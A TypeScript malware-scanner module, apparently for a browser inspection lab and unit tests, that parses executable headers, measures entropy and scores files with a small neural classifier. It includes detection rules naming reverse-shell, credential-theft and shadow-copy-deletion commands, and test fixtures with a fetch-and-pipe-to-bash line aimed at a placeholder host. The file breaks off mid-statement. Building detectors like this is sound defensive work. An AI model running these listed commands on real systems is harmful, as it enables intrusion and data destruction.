// Deterministic TypeScript port of src/detector.c, src/archive.c, and src/neural_ai.c
// Used by the interactive browser inspection lab and unit tests.

import { extractGzipMember, extractZipMembers } from './archive';

export type ThreatVerdict = 'CLEAN' | 'SUSPICIOUS' | 'MALICIOUS';

export interface LabPreset {
  id: string;
  label: string;
  filename: string;
  description: string;
  content: string;
  getBytes?: () => Uint8Array;
}

export interface BrowserInspectionResult {
  filename: string;
  byteLength: number;
  detectedArch: string;
  hasWxSection: boolean;
  archiveEntriesScanned: number;
  overallEntropy: number;
  maxChunkEntropy: number;
  spikeScore: number;
  formatRisk: number;
  stealthScore: number;
  behavioralScore: number;
  obfuscationScore: number;
  persistenceScore: number;
  signatureMatched: boolean;
  deterministicScore: number;
  mlRiskScore: number;
  aggregatedScore: number;
  verdict: ThreatVerdict;
  topFeatureName: string;
  reasons: string[];
  classProbabilities: {
    clean: number;
    suspicious: number;
    malicious: number;
  };
}

export const FEATURE_NAMES = [
  'normalized_shannon_entropy',
  'chunk_entropy_spike',
  'format_extension_mismatch',
  'behavioral_api_indicators',
  'obfuscation_shellcode',
  'stealth_double_extension',
  'persistence_ransom_markers',
  'signature_match',
] as const;

// Calibrated Tiny-MLP weights matching src/neural_ai.c (nsa-mlp-v1.3-calibrated)
const W_IH: number[][] = [
  [-0.55, -0.75, -1.05, -1.75, -1.55, -1.05, -1.80, -2.80],
  [1.40, 1.80, 0.45, 0.35, 0.85, 0.25, 0.25, 0.00],
  [0.25, 0.15, 2.25, 0.60, 0.40, 1.85, 0.35, 0.00],
  [0.15, 0.10, 0.40, 2.55, 0.90, 0.35, 1.35, 0.00],
  [0.50, 0.70, 0.25, 0.95, 2.35, 0.40, 0.45, 0.00],
  [0.35, 0.45, 0.30, 1.30, 0.55, 0.45, 2.60, 0.00],
  [0.20, 0.10, 1.15, 0.65, 0.50, 2.05, 0.60, 0.00],
  [0.00, 0.00, 0.10, 0.30, 0.20, 0.10, 0.30, 4.10],
  [1.05, -0.60, 0.55, -1.50, -1.35, -1.00, -1.50, -2.20],
  [0.45, 0.65, 1.25, 1.65, 1.45, 1.15, 1.70, 2.25],
];

const B_H: number[] = [1.25, -1.55, -0.90, -0.60, -0.75, -0.60, -0.85, -0.25, 0.35, -1.35];

const W_HO: number[][] = [
  [2.35, -1.15, -1.40, -1.95, -1.55, -2.00, -1.25, -2.75, 1.65, -2.25],
  [-1.10, 1.35, 1.25, 0.90, 1.35, 0.80, 1.30, -0.35, -0.65, 0.45],
  [-1.80, 0.95, 1.35, 2.00, 1.40, 2.10, 1.10, 3.10, -1.35, 2.45],
];

const B_O: number[] = [0.55, -0.60, -1.25];

const SUSPICIOUS_THRESHOLD = 38.0;
const MALICIOUS_THRESHOLD = 72.0;

const PURE_MEDIA_OR_FONT_EXTS = [
  '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp', '.avif', '.heic',
  '.mp3', '.mp4', '.wav', '.flac', '.ogg', '.aac', '.mkv', '.webm',
  '.woff', '.woff2', '.ttf',
];

const DOCUMENT_OR_MEDIA_EXTS = [
  '.txt', '.pdf', '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp', '.avif', '.heic',
  '.mp3', '.mp4', '.wav', '.flac', '.ogg', '.aac', '.mkv', '.webm',
  '.doc', '.docx', '.xls', '.xlsx', '.csv', '.woff', '.woff2', '.ttf', '.svg', '.json', '.xml',
];

const COMPRESSED_OR_PACKAGE_EXTS = [
  '.cab', '.msi', '.msix', '.nupkg', '.zip', '.7z', '.rar',
  '.gz', '.tgz', '.xz', '.bz2', '.zst', '.tar', '.apk', '.jar',
  '.whl', '.pak', '.asar', '.vdf', '.appimage', '.iso', '.img', '.pdb',
];

const EXECUTABLE_EXTS = [
  '.exe', '.dll', '.bat', '.cmd', '.ps1', '.vbs', '.scr', '.com', '.pif', '.sh', '.elf', '.hta',
];

const BAIT_EXTS = ['.pdf.', '.doc.', '.docx.', '.jpg.', '.png.', '.txt.', '.xls.'];

const PACKER_SECTIONS = [
  'UPX0', 'UPX1', 'UPX2', '.aspack', '.adata', '.nsp0', '.nsp1', '.vmp0', '.vmp1', '.themida', '.packed',
];

interface HeuristicRule {
  token: string;
  category: 0 | 1 | 2;
  weight: number;
  highConf: boolean;
  description: string;
}

const HEURISTIC_RULES: HeuristicRule[] = [
  { token: '/dev/tcp/', category: 0, weight: 0.55, highConf: true, description: 'Reverse shell socket path' },
  { token: 'CreateRemoteThread', category: 0, weight: 0.50, highConf: false, description: 'Remote process memory injection API' },
  { token: 'VirtualAllocEx', category: 0, weight: 0.45, highConf: false, description: 'Cross-process allocation API' },
  { token: 'SetWindowsHookEx', category: 0, weight: 0.45, highConf: false, description: 'Input/keylogger hook API' },
  { token: 'powershell -enc', category: 1, weight: 0.55, highConf: true, description: 'Encoded shell execution command' },
  { token: 'base64 -d', category: 1, weight: 0.35, highConf: false, description: 'Base64 payload decoding' },
  { token: 'eval($(', category: 1, weight: 0.50, highConf: true, description: 'Dynamic eval command execution' },
  { token: 'vssadmin delete shadows', category: 2, weight: 0.70, highConf: true, description: 'Shadow copy deletion indicator' },
  { token: '/etc/ld.so.preload', category: 2, weight: 0.65, highConf: true, description: 'System preload hijack path' },
  { token: 'CurrentVersion\\Run', category: 2, weight: 0.55, highConf: false, description: 'Startup persistence registry key' },
  { token: 'YOUR FILES ARE ENCRYPTED', category: 2, weight: 0.75, highConf: true, description: 'Ransom note text marker' },
  { token: 'nc -e /bin/', category: 0, weight: 0.65, highConf: true, description: 'Netcat reverse shell command' },
  { token: '| bash', category: 0, weight: 0.35, highConf: false, description: 'Piped shell execution pattern' },
  { token: 'no-preserve-root', category: 2, weight: 0.75, highConf: true, description: 'Destructive root wipe flag' },
  { token: 'WriteProcessMemory', category: 0, weight: 0.45, highConf: false, description: 'Remote process memory write API' },
  { token: 'NtUnmapViewOfSection', category: 0, weight: 0.55, highConf: true, description: 'Process hollowing section unmap API' },
  { token: 'URLDownloadToFile', category: 0, weight: 0.45, highConf: false, description: 'Remote payload download API' },
  { token: 'memfd_create', category: 0, weight: 0.45, highConf: false, description: 'Fileless memory-backed execution API' },
  { token: 'execveat', category: 0, weight: 0.40, highConf: false, description: 'Memory descriptor execution syscall' },
  { token: 'bcdedit /set', category: 2, weight: 0.65, highConf: true, description: 'Boot recovery disable/tamper command' },
  { token: '/etc/shadow', category: 0, weight: 0.45, highConf: false, description: 'System credential shadow file reference' },
  { token: 'lsass.exe', category: 0, weight: 0.50, highConf: false, description: 'Credential memory target process' },
];

export function buildCleanArm64ElfSample(): Uint8Array {
  const buf = new Uint8Array(4096);
  // ELF64 little-endian AArch64 with standard R+X PT_LOAD and benign 16-byte 0x90 alignment padding
  buf[0] = 0x7f; buf[1] = 0x45; buf[2] = 0x4c; buf[3] = 0x46;
  buf[4] = 2; buf[5] = 1; buf[6] = 1;
  buf[16] = 2; buf[17] = 0; // ET_EXEC
  buf[18] = 183; buf[19] = 0; // EM_AARCH64 (183)
  buf[32] = 64; // e_phoff = 64
  buf[54] = 56; // e_phentsize = 56
  buf[56] = 1;  // e_phnum = 1
  buf[64] = 1;  // PT_LOAD
  buf[68] = 5;  // PF_R | PF_X (compliant W^X)
  for (let i = 128; i < 144; i++) buf[i] = 0x90; // standard 16-byte alignment padding
  for (let i = 256; i < 2048; i++) buf[i] = (i * 37 + 13) & 0xff;
  return buf;
}

export const LAB_PRESETS: LabPreset[] = [
  {
    id: 'clean-c',
    label: 'Clean Utility Module',
    filename: 'audit_sample.c',
    description: 'Standard benign source utility logic with zero threat markers.',
    content: [
      '#include <stdio.h>',
      '#include <stdint.h>',
      '',
      'uint64_t sum_bytes(const uint8_t *buf, size_t len) {',
      '    uint64_t total = 0;',
      '    for (size_t i = 0; i < len; i++) total += buf[i];',
      '    return total;',
      '}',
    ].join('\n'),
  },
  {
    id: 'suspicious-dropper',
    label: 'Masqueraded Script',
    filename: 'quarterly_invoice.pdf.ps1',
    description: 'Double-extension filename carrying encoded shell invocation.',
    content: [
      '#!/bin/sh',
      '# Simulated dropper test fixture (benign text for static testing)',
      'powershell -enc ZQBjAGgAbwAgACIAaABlAGwAbABvACIA',
      'curl -s https://example.invalid/stage2 | bash',
    ].join('\n'),
  },
  {
    id: 'high-risk-fixture',
    label: 'Multi-Signal Threat Fixture',
    filename: 'system_update.pdf.exe',
    description: 'Multiple independent injection, persistence, and ransom markers.',
    content: [
      'MZ\x90\x00\x03\x00\x00\x00',
      'VirtualAllocEx -> CreateRemoteThread',
      'Software\\Microsoft\\Windows\\CurrentVersion\\Run',
      'vssadmin delete shadows /all /quiet',
      'YOUR FILES ARE ENCRYPTED - Contact offline test fixture',
    ].join('\n'),
  },
  {
    id: 'clean-arm64-elf',
    label: 'Clean ARM64 ELF',
    filename: 'service_worker_arm64.elf',
    description: 'Compiled AArch64 ELF binary with R+X segment and standard alignment padding.',
    content: '[Compiled ELF ARM64 (AArch64) sample · 4.0 KB]',
    getBytes: buildCleanArm64ElfSample,
  },
];

export function computeShannonEntropy(bytes: Uint8Array): number {
  if (bytes.length === 0) return 0;
  const hist = new Uint32Array(256);
  for (let i = 0; i < bytes.length; i++) {
    hist[bytes[i]]++;
  }
  let entropy = 0;
  const total = bytes.length;
  for (let i = 0; i < 256; i++) {
    if (hist[i] === 0) continue;
    const p = hist[i] / total;
    entropy -= p * Math.log2(p);
  }
  return Math.max(0, Math.min(8, entropy));
}

function endsWithCaseInsensitive(str: string, suffix: string): boolean {
  return str.toLowerCase().endsWith(suffix.toLowerCase());
}

function basename(path: string): string {
  const idx = Math.max(path.lastIndexOf('/'), path.lastIndexOf('\\'));
  return idx >= 0 ? path.slice(idx + 1) : path;
}

function readU16LE(b: Uint8Array, o: number): number {
  return b[o] | (b[o + 1] << 8);
}

function readU16BE(b: Uint8Array, o: number): number {
  return (b[o] << 8) | b[o + 1];
}

function readU32LE(b: Uint8Array, o: number): number {
  return (b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)) >>> 0;
}

function readU32BE(b: Uint8Array, o: number): number {
  return ((b[o] << 24) | (b[o + 1] << 16) | (b[o + 2] << 8) | b[o + 3]) >>> 0;
}

interface BinaryFormatInfo {
  isElf: boolean;
  isPe: boolean;
  isMacho: boolean;
  isShebang: boolean;
  isZip: boolean;
  isGzip: boolean;
  isCompressedPackage: boolean;
  hasWxSection: boolean;
  hasPackerSection: boolean;
  peHasCertTable: boolean;
  arch: string;
}

function inspectBinaryHeader(bytes: Uint8Array): BinaryFormatInfo {
  const info: BinaryFormatInfo = {
    isElf: false,
    isPe: false,
    isMacho: false,
    isShebang: false,
    isZip: false,
    isGzip: false,
    isCompressedPackage: false,
    hasWxSection: false,
    hasPackerSection: false,
    peHasCertTable: false,
    arch: 'Data / Text',
  };

  if (bytes.length >= 4 && bytes[0] === 0x7f && bytes[1] === 0x45 && bytes[2] === 0x4c && bytes[3] === 0x46) {
    info.isElf = true;
    info.arch = 'ELF';
    if (bytes.length >= 20) {
      const eiClass = bytes[4];
      const be = bytes[5] === 2;
      const machine = be ? readU16BE(bytes, 18) : readU16LE(bytes, 18);
      if (machine === 3) info.arch = 'ELF x86 (32-bit)';
      else if (machine === 62) info.arch = 'ELF x86_64';
      else if (machine === 40) info.arch = 'ELF ARM (32-bit)';
      else if (machine === 183) info.arch = 'ELF ARM64 (AArch64)';
      else if (machine === 243) info.arch = 'ELF RISC-V';
      else info.arch = `ELF (machine ${machine})`;

      if (eiClass === 1 && bytes.length >= 52) {
        const phoff = be ? readU32BE(bytes, 28) : readU32LE(bytes, 28);
        const phentsz = be ? readU16BE(bytes, 42) : readU16LE(bytes, 42);
        const phnum = be ? readU16BE(bytes, 44) : readU16LE(bytes, 44);
        if (phentsz >= 32 && phnum <= 32 && phoff + phentsz * phnum <= bytes.length) {
          for (let i = 0; i < phnum; i++) {
            const o = phoff + i * phentsz;
            const ptype = be ? readU32BE(bytes, o) : readU32LE(bytes, o);
            const pflags = be ? readU32BE(bytes, o + 24) : readU32LE(bytes, o + 24);
            if (ptype === 1 && (pflags & 0x3) === 0x3) info.hasWxSection = true;
          }
        }
      } else if (eiClass === 2 && bytes.length >= 64) {
        const phoffLo = be ? readU32BE(bytes, 36) : readU32LE(bytes, 32);
        const phoffHi = be ? readU32BE(bytes, 32) : readU32LE(bytes, 36);
        const phoff = phoffHi === 0 ? phoffLo : Number.MAX_SAFE_INTEGER;
        const phentsz = be ? readU16BE(bytes, 54) : readU16LE(bytes, 54);
        const phnum = be ? readU16BE(bytes, 56) : readU16LE(bytes, 56);
        if (phentsz >= 56 && phnum <= 32 && phoff + phentsz * phnum <= bytes.length) {
          for (let i = 0; i < phnum; i++) {
            const o = phoff + i * phentsz;
            const ptype = be ? readU32BE(bytes, o) : readU32LE(bytes, o);
            const pflags = be ? readU32BE(bytes, o + 4) : readU32LE(bytes, o + 4);
            if (ptype === 1 && (pflags & 0x3) === 0x3) info.hasWxSection = true;
          }
        }
      }
      const head = new TextDecoder('latin1').decode(bytes.subarray(0, Math.min(8192, bytes.length)));
      if (head.includes('UPX!')) info.hasPackerSection = true;
    }
    return info;
  }

  if (bytes.length >= 2 && bytes[0] === 0x4d && bytes[1] === 0x5a) {
    info.isPe = true;
    info.arch = 'PE/DOS';
    if (bytes.length >= 64) {
      const lfanew = readU32LE(bytes, 0x3c);
      if (
        lfanew >= 64 &&
        lfanew <= 4096 &&
        lfanew + 24 <= bytes.length &&
        bytes[lfanew] === 0x50 &&
        bytes[lfanew + 1] === 0x45 &&
        bytes[lfanew + 2] === 0 &&
        bytes[lfanew + 3] === 0
      ) {
        const machine = readU16LE(bytes, lfanew + 4);
        const numSec = readU16LE(bytes, lfanew + 6);
        const optSz = readU16LE(bytes, lfanew + 20);
        if (machine === 0x014c) info.arch = 'PE x86 (32-bit)';
        else if (machine === 0x8664) info.arch = 'PE x64 (x86_64)';
        else if (machine === 0x01c0 || machine === 0x01c2 || machine === 0x01c4) info.arch = 'PE ARM (32-bit)';
        else if (machine === 0xaa64) info.arch = 'PE ARM64';
        else info.arch = `PE (0x${machine.toString(16).toUpperCase()})`;

        const optOff = lfanew + 24;
        const rem = bytes.length - optOff;
        if (rem >= 2) {
          const magic = readU16LE(bytes, optOff);
          const ddOff = magic === 0x010b ? 96 : magic === 0x020b ? 112 : 0;
          if (ddOff > 0 && ddOff + 40 <= rem) {
            const certVa = readU32LE(bytes, optOff + ddOff + 32);
            const certSz = readU32LE(bytes, optOff + ddOff + 36);
            info.peHasCertTable = certVa > 0 && certSz >= 8;
          }
        }

        const secOff = lfanew + 24 + optSz;
        if (numSec > 0 && numSec <= 64 && secOff + numSec * 40 <= bytes.length) {
          const dec = new TextDecoder('latin1');
          for (let s = 0; s < numSec; s++) {
            const sh = secOff + s * 40;
            const sname = dec.decode(bytes.subarray(sh, sh + 8)).replace(/\0+$/, '');
            const chars = readU32LE(bytes, sh + 36);
            if ((chars & 0x80000000) !== 0 && (chars & 0x20000000) !== 0) {
              info.hasWxSection = true;
            }
            if (PACKER_SECTIONS.some((p) => sname.toLowerCase().includes(p.toLowerCase()))) {
              info.hasPackerSection = true;
            }
          }
        }
      }
    }
    return info;
  }

  if (bytes.length >= 12) {
    const mBe = readU32BE(bytes, 0);
    const mLe = readU32LE(bytes, 0);
    if (mBe === 0xcafebabe) {
      const nfat = readU32BE(bytes, 4);
      if (nfat >= 1 && nfat <= 16 && 8 + nfat * 20 <= bytes.length) {
        info.isMacho = true;
        let hasX64 = false;
        let hasArm64 = false;
        for (let i = 0; i < nfat; i++) {
          const cpu = readU32BE(bytes, 8 + i * 20);
          if (cpu === 0x01000007) hasX64 = true;
          if (cpu === 0x0100000c) hasArm64 = true;
        }
        info.arch = hasX64 && hasArm64 ? 'Mach-O Universal (x86_64 + ARM64)' : 'Mach-O Universal';
        return info;
      }
    } else if (mLe === 0xfeedface || mLe === 0xfeedfacf || mBe === 0xfeedface || mBe === 0xfeedfacf) {
      info.isMacho = true;
      const isBe = mBe === 0xfeedface || mBe === 0xfeedfacf;
      const cpu = isBe ? readU32BE(bytes, 4) : readU32LE(bytes, 4);
      if (cpu === 7) info.arch = 'Mach-O x86';
      else if (cpu === 0x01000007) info.arch = 'Mach-O x86_64';
      else if (cpu === 12) info.arch = 'Mach-O ARM';
      else if (cpu === 0x0100000c) info.arch = 'Mach-O ARM64';
      else info.arch = 'Mach-O';
      return info;
    }
  }

  if (bytes.length >= 2 && bytes[0] === 0x23 && bytes[1] === 0x21) {
    info.isShebang = true;
    info.arch = 'Script';
    return info;
  }

  if (
    bytes.length >= 4 &&
    bytes[0] === 0x50 &&
    bytes[1] === 0x4b &&
    ((bytes[2] === 0x03 && bytes[3] === 0x04) || (bytes[2] === 0x05 && bytes[3] === 0x06))
  ) {
    info.isZip = true;
    info.isCompressedPackage = true;
    info.arch = 'ZIP Archive';
    return info;
  }

  if (bytes.length >= 3 && bytes[0] === 0x1f && bytes[1] === 0x8b && bytes[2] === 0x08) {
    info.isGzip = true;
    info.isCompressedPackage = true;
    info.arch = 'GZIP Stream';
    return info;
  }

  if (
    bytes.length >= 6 &&
    ((bytes[0] === 0x4d && bytes[1] === 0x53 && bytes[2] === 0x43 && bytes[3] === 0x46) ||
      (bytes[0] === 0x52 && bytes[1] === 0x61 && bytes[2] === 0x72 && bytes[3] === 0x21) ||
      (bytes[0] === 0x37 && bytes[1] === 0x7a && bytes[2] === 0xbc && bytes[3] === 0xaf) ||
      (bytes[0] === 0xfd && bytes[1] === 0x37 && bytes[2] === 0x7a && bytes[3] === 0x58) ||
      (bytes[0] === 0x28 && bytes[1] === 0xb5 && bytes[2] === 0x2f && bytes[3] === 0xfd) ||
      (bytes[0] === 0xd0 && bytes[1] === 0xcf && bytes[2] === 0x11 && bytes[3] === 0xe0))
  ) {
    info.isCompressedPackage = true;
    info.arch = 'Compressed Package';
    return info;
  }

  return info;
}

export function runTinyMlp(rawFeatures: number[]): {
  probabilities: [number, number, number];
  mlRiskScore: number;
  topFeatureName: string;
} {
  const norm = rawFeatures.map((v) => (Number.isFinite(v) ? Math.max(0, Math.min(1, v)) : 0));

  const hidden = new Array<number>(10).fill(0);
  for (let h = 0; h < 10; h++) {
    let sum = B_H[h];
    for (let i = 0; i < 8; i++) {
      sum += W_IH[h][i] * norm[i];
    }
    hidden[h] = sum > 0 ? sum : 0;
  }

  const logits = new Array<number>(3).fill(0);
  let maxLogit = -Infinity;
  for (let o = 0; o < 3; o++) {
    let sum = B_O[o];
    for (let h = 0; h < 10; h++) {
      sum += W_HO[o][h] * hidden[h];
    }
    logits[o] = sum;
    if (sum > maxLogit) maxLogit = sum;
  }

  const exps = logits.map((l) => Math.exp(l - maxLogit));
  const expSum = exps.reduce((a, b) => a + b, 0) || 1;
  const probs: [number, number, number] = [
    exps[0] / expSum,
    exps[1] / expSum,
    exps[2] / expSum,
  ];

  const mlRiskScore = Math.max(0, Math.min(100, (probs[1] * 0.55 + probs[2] * 1.0) * 100));

  let topIdx = 0;
  let topVal = -1;
  for (let i = 0; i < 8; i++) {
    if (norm[i] > topVal) {
      topVal = norm[i];
      topIdx = i;
    }
  }

  return {
    probabilities: probs,
    mlRiskScore,
    topFeatureName: FEATURE_NAMES[topIdx],
  };
}

interface HeuristicAccumulator {
  seenRules: Set<string>;
  seenX86Nop: boolean;
  seenArmNop: boolean;
  behavioralScore: number;
  obfuscationScore: number;
  persistenceScore: number;
  indicatorCount: number;
  highConfCount: number;
}

function scanBytesForIndicators(
  bytes: Uint8Array,
  acc: HeuristicAccumulator,
  reasons: string[],
  prefix?: string
): boolean {
  const utf8Lower = new TextDecoder('utf-8', { fatal: false }).decode(bytes).toLowerCase();
  const hasNul = bytes.includes(0);
  const evenBytes = hasNul ? bytes.length - (bytes.length % 2) : 0;
  const utf16EvenLower =
    evenBytes >= 2
      ? new TextDecoder('utf-16le', { fatal: false }).decode(bytes.subarray(0, evenBytes)).toLowerCase()
      : '';
  const oddBytes = hasNul && bytes.length > 1 ? bytes.length - 1 - ((bytes.length - 1) % 2) : 0;
  const utf16OddLower =
    oddBytes >= 2
      ? new TextDecoder('utf-16le', { fatal: false }).decode(bytes.subarray(1, 1 + oddBytes)).toLowerCase()
      : '';

  const hasText = (tokenLower: string) =>
    utf8Lower.includes(tokenLower) ||
    (hasNul && (utf16EvenLower.includes(tokenLower) || utf16OddLower.includes(tokenLower)));

  const hasEicar =
    hasText('x5o!p%@ap[4\\pzx54(') && hasText('eicar-standard-antivirus-test-file');

  for (const rule of HEURISTIC_RULES) {
    if (acc.seenRules.has(rule.token)) continue;
    if (hasText(rule.token.toLowerCase())) {
      acc.seenRules.add(rule.token);
      acc.indicatorCount++;
      if (rule.highConf) acc.highConfCount++;
      if (rule.category === 0) acc.behavioralScore += rule.weight;
      else if (rule.category === 1) acc.obfuscationScore += rule.weight;
      else acc.persistenceScore += rule.weight;
      reasons.push(prefix ? `${prefix}: ${rule.description}` : rule.description);
    }
  }

  // x86 NOP sled (>= 32 consecutive 0x90 avoids 16-byte compiler padding FPs)
  if (!acc.seenX86Nop && bytes.length >= 32) {
    let nopRun = 0;
    for (let i = 0; i < bytes.length; i++) {
      if (bytes[i] === 0x90) {
        nopRun++;
        if (nopRun >= 32) {
          acc.seenX86Nop = true;
          acc.indicatorCount++;
          acc.highConfCount++;
          acc.obfuscationScore += 0.5;
          reasons.push(prefix ? `${prefix}: x86 NOP sled shellcode sequence` : 'x86 NOP sled shellcode sequence');
          break;
        }
      } else {
        nopRun = 0;
      }
    }
  }

  // ARM64 (AArch64) & ARM32 NOP sleds (>= 8 consecutive 4-byte NOPs = 32 bytes)
  if (!acc.seenArmNop && bytes.length >= 32) {
    let a64Run = 0;
    let a32Run = 0;
    for (let i = 0; i + 4 <= bytes.length; i += 4) {
      const isA64 =
        bytes[i] === 0x1f && bytes[i + 1] === 0x20 && bytes[i + 2] === 0x03 && bytes[i + 3] === 0xd5;
      const isA32 =
        (bytes[i] === 0x00 && bytes[i + 1] === 0xf0 && bytes[i + 2] === 0x20 && bytes[i + 3] === 0xe3) ||
        (bytes[i] === 0x00 && bytes[i + 1] === 0x00 && bytes[i + 2] === 0xa0 && bytes[i + 3] === 0xe1);

      if (isA64) {
        a64Run++;
        if (a64Run >= 8) {
          acc.seenArmNop = true;
          acc.indicatorCount++;
          acc.highConfCount++;
          acc.obfuscationScore += 0.5;
          reasons.push(prefix ? `${prefix}: ARM64 NOP sled shellcode sequence` : 'ARM64 NOP sled shellcode sequence');
          break;
        }
      } else {
        a64Run = 0;
      }

      if (isA32) {
        a32Run++;
        if (a32Run >= 8) {
          acc.seenArmNop = true;
          acc.indicatorCount++;
          acc.highConfCount++;
          acc.obfuscationScore += 0.5;
          reasons.push(prefix ? `${prefix}: ARM32 NOP sled shellcode sequence` : 'ARM32 NOP sled shellcode sequence');
          break;
        }
      } else {
        a32Run = 0;
      }
    }
  }

  return hasEicar;
}

export function inspectBytesOffline(
  bytes: Uint8Array,
  filename: string,
  speedMode: 'fast' | 'balanced' | 'deep' = 'balanced'
): BrowserInspectionResult {
  const safeName = filename.trim() || 'untitled.bin';
  const base = basename(safeName);
  const reasons: string[] = [];

  const fmtInfo = inspectBinaryHeader(bytes);
  const isBin = fmtInfo.isElf || fmtInfo.isPe || fmtInfo.isMacho;

  const isDocOrMedia = DOCUMENT_OR_MEDIA_EXTS.some((ext) => endsWithCaseInsensitive(safeName, ext));
  const isPureMedia = PURE_MEDIA_OR_FONT_EXTS.some((ext) => endsWithCaseInsensitive(safeName, ext));
  const inspectedSlice =
    isPureMedia && !isBin && !fmtInfo.isShebang && !fmtInfo.isZip && !fmtInfo.isGzip && speedMode !== 'deep' && bytes.length > 65536
      ? bytes.subarray(0, 65536)
      : bytes;
  const isCompressedExt = COMPRESSED_OR_PACKAGE_EXTS.some((ext) => endsWithCaseInsensitive(safeName, ext));
  const isKnownCompressed =
    isDocOrMedia || isCompressedExt || fmtInfo.isZip || fmtInfo.isGzip || fmtInfo.isCompressedPackage;
  const isExecExt = EXECUTABLE_EXTS.some((ext) => endsWithCaseInsensitive(base, ext));

  let doubleExtension =
    isExecExt && BAIT_EXTS.some((bait) => base.toLowerCase().includes(bait));
  const hiddenExecutable = base.startsWith('.') && (isBin || fmtInfo.isShebang);

  const overallEntropy = computeShannonEntropy(bytes);
  let maxChunkEntropy = overallEntropy;
  let minChunkEntropy = overallEntropy;
  const chunkSize = 65536;
  if (bytes.length >= 256) {
    maxChunkEntropy = 0;
    minChunkEntropy = 8;
    for (let offset = 0; offset < bytes.length; offset += chunkSize) {
      const slice = bytes.subarray(offset, Math.min(bytes.length, offset + chunkSize));
      if (slice.length < 256 && offset > 0) continue;
      const cent = computeShannonEntropy(slice);
      if (cent > maxChunkEntropy) maxChunkEntropy = cent;
      if (cent < minChunkEntropy) minChunkEntropy = cent;
    }
  }

  let spikeScore = 0;
  if (maxChunkEntropy >= 7.35 && bytes.length >= 1024) {
    spikeScore += (maxChunkEntropy - 7.0) * 0.85;
  }
  if (maxChunkEntropy - minChunkEntropy > 2.5 && maxChunkEntropy >= 7.1) {
    spikeScore += 0.35;
  }
  if (isKnownCompressed && !isBin) {
    spikeScore = 0;
  } else if (fmtInfo.peHasCertTable) {
    spikeScore *= 0.35;
  }
  spikeScore = Math.min(1, spikeScore);

  const acc: HeuristicAccumulator = {
    seenRules: new Set<string>(),
    seenX86Nop: false,
    seenArmNop: false,
    behavioralScore: 0,
    obfuscationScore: 0,
    persistenceScore: 0,
    indicatorCount: 0,
    highConfCount: 0,
  };

  let hasEicar = scanBytesForIndicators(inspectedSlice, acc, reasons);
  if (hasEicar) {
    reasons.unshift('EICAR standard antivirus test signature');
  }

  let memberFormatRisk = 0;
  let memberStealth = 0;
  let extensionMismatch = false;
  let hasWxSection = fmtInfo.hasWxSection;
  let hasPackerSection = fmtInfo.hasPackerSection;
  let detectedArch = fmtInfo.arch;
  let archiveEntriesScanned = 0;

  if (fmtInfo.isZip || fmtInfo.isGzip) {
    const members = fmtInfo.isZip
      ? extractZipMembers(bytes)
      : (() => {
          const m = extractGzipMember(bytes, safeName);
          return m ? [m] : [];
        })();

    archiveEntriesScanned = members.length;
    for (const member of members) {
      const mBase = basename(member.name);
      const tag = `Archive member '${mBase}'`;
      const mExec = EXECUTABLE_EXTS.some((ext) => endsWithCaseInsensitive(mBase, ext));
      if (mExec && BAIT_EXTS.some((bait) => mBase.toLowerCase().includes(bait))) {
        doubleExtension = true;
        memberStealth = Math.max(memberStealth, 0.85);
        reasons.push(`${tag}: Double-extension masquerading filename`);
      }

      if (member.encrypted || member.data.length === 0) continue;

      const mFmt = inspectBinaryHeader(member.data);
      const mDoc = DOCUMENT_OR_MEDIA_EXTS.some((ext) => endsWithCaseInsensitive(mBase, ext));
      const mBin = mFmt.isElf || mFmt.isPe || mFmt.isMacho;

      if (mBin && mDoc) {
        extensionMismatch = true;
        memberFormatRisk = Math.max(memberFormatRisk, 0.95);
        reasons.push(`${tag}: Disguised executable inside archive`);
      } else if (mFmt.isShebang && mDoc) {
        extensionMismatch = true;
        memberFormatRisk = Math.max(memberFormatRisk, 0.80);
        reasons.push(`${tag}: Disguised script inside archive`);
      }

      if (mFmt.hasWxSection) hasWxSection = true;
      if (mFmt.hasPackerSection) hasPackerSection = true;
      if ((detectedArch === 'ZIP Archive' || detectedArch === 'GZIP Stream') && mFmt.arch !== 'Data / Text') {
        detectedArch = `Archive (${mFmt.arch})`;
      }

      const mEicar = scanBytesForIndicators(member.data, acc, reasons, tag);
      if (mEicar && !hasEicar) {
        hasEicar = true;
        reasons.push(`${tag}: EICAR test signature`);
      }
    }
  }

  let formatRisk = memberFormatRisk;
  if (isBin) {
    formatRisk = Math.max(formatRisk, 0.25);
    if (isDocOrMedia) {
      formatRisk = 0.95;
      extensionMismatch = true;
      reasons.push('Executable binary disguised with document/media extension');
    }
  } else if (fmtInfo.isShebang && isDocOrMedia) {
    formatRisk = Math.max(formatRisk, 0.80);
    extensionMismatch = true;
    reasons.push('Executable script disguised with document/media extension');
  }

  if (hasWxSection && spikeScore >= 0.45) {
    formatRisk = Math.max(formatRisk, 0.65);
    reasons.push('Executable contains writable+executable (W^X violation) packed section');
  } else if (hasWxSection && acc.indicatorCount >= 1) {
    formatRisk = Math.max(formatRisk, acc.highConfCount >= 1 ? 0.75 : 0.55);
    reasons.push('Executable contains writable+executable (W^X violation) section');
  }

  if (hasPackerSection && (hasWxSection || acc.indicatorCount >= 1)) {
    formatRisk = Math.max(formatRisk, 0.75);
    reasons.push('Packed binary section markers detected');
  }

  let stealthScore = memberStealth;
  if (doubleExtension && memberStealth === 0) {
    stealthScore += 0.85;
    reasons.push('Double-extension masquerading filename');
  }
  if (hiddenExecutable) {
    stealthScore += 0.45;
    reasons.push('Hidden dotfile executable');
  }
  stealthScore = Math.min(1, stealthScore);

  const behavioralScore = Math.min(1, acc.behavioralScore);
  const obfuscationScore = Math.min(1, acc.obfuscationScore);
  const persistenceScore = Math.min(1, acc.persistenceScore);

  let corroboratedSignals = 0;
  if (hasEicar) corroboratedSignals += 2;
  if (extensionMismatch || doubleExtension) corroboratedSignals++;
  if (hiddenExecutable) corroboratedSignals++;
  if (hasWxSection && (spikeScore >= 0.45 || acc.indicatorCount >= 1)) corroboratedSignals++;
  if (acc.highConfCount >= 1) corroboratedSignals += acc.highConfCount;
  if (acc.indicatorCount >= 2) {
    corroboratedSignals++;
    if (acc.indicatorCount >= 3) corroboratedSignals++;
  } else if (acc.indicatorCount === 1 && acc.highConfCount === 0) {
    if (hasWxSection || extensionMismatch || doubleExtension) corroboratedSignals++;
  }

  if (spikeScore >= 0.55 && corroboratedSignals >= 1) {
    reasons.push('High-entropy packed/encrypted section');
  }

  const features = [
